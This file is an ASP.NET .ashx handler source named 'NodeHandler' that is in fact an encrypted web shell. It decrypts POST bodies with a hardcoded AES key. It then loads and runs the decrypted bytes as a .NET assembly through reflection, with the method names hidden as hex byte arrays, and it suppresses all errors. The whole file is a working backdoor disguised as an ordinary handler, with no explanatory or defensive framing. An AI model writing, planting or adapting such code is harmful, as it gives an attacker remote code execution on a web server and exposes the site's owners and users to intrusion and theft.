<%@ webhandler language="C#" class="NodeHandler" %>
using System;
using System.Web;
using System.Reflection;
public class NodeHandler : IHttpHandler, System.Web.SessionState.IRequiresSessionState
{
    static string k = "a06b3f422941428d";
    public bool IsReusable { get { return true; } }
    private static byte[] A(byte[] d, bool e)
    {
        System.Security.Cryptography.RijndaelManaged a = new System.Security.Cryptography.RijndaelManaged();
        a.Mode = System.Security.Cryptography.CipherMode.ECB;
        a.Key = System.Text.Encoding.UTF8.GetBytes(k);
        a.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
        return e ? a.CreateEncryptor().TransformFinalBlock(d, 0, d.Length) : a.CreateDecryptor().TransformFinalBlock(d, 0, d.Length);
    }
    private byte[] Decrypt(byte[] d)
    {
        byte[] r = System.Convert.FromBase64String(System.Text.Encoding.UTF8.GetString(d).Trim());
        return A(r, false);
    }
    private byte[] Encrypt(byte[] d)
    {
        return System.Text.Encoding.UTF8.GetBytes(System.Convert.ToBase64String(A(d, true)));
    }
    public void ProcessRequest(HttpContext ctx)
    {
        if ("POST".Equals(ctx.Request.HttpMethod))
        {
            byte[] c = ctx.Request.BinaryRead(ctx.Request.ContentLength);
            try
            {
                byte[] m = Decrypt(c);
                Type t = Type.GetType(System.Text.Encoding.ASCII.GetString(new byte[] { 0x53, 0x79, 0x73, 0x74, 0x65, 0x6d, 0x2e, 0x52, 0x65, 0x66, 0x6c, 0x65, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x2e, 0x41, 0x73, 0x73, 0x65, 0x6d, 0x62, 0x6c, 0x79 }));
                object o = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x4c, 0x6f, 0x61, 0x64 }), new Type[] { typeof(byte[]) }).Invoke(null, new object[] { m });
                object p = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x49, 0x6e, 0x73, 0x74, 0x61, 0x6e, 0x63, 0x65 }), new Type[] { typeof(string) }).Invoke(o, new object[] { System.Text.Encoding.ASCII.GetString(new byte[] { 0x55 }) });
                p.Equals(ctx);
            }
            catch (Exception e) { }
        }
    }
}
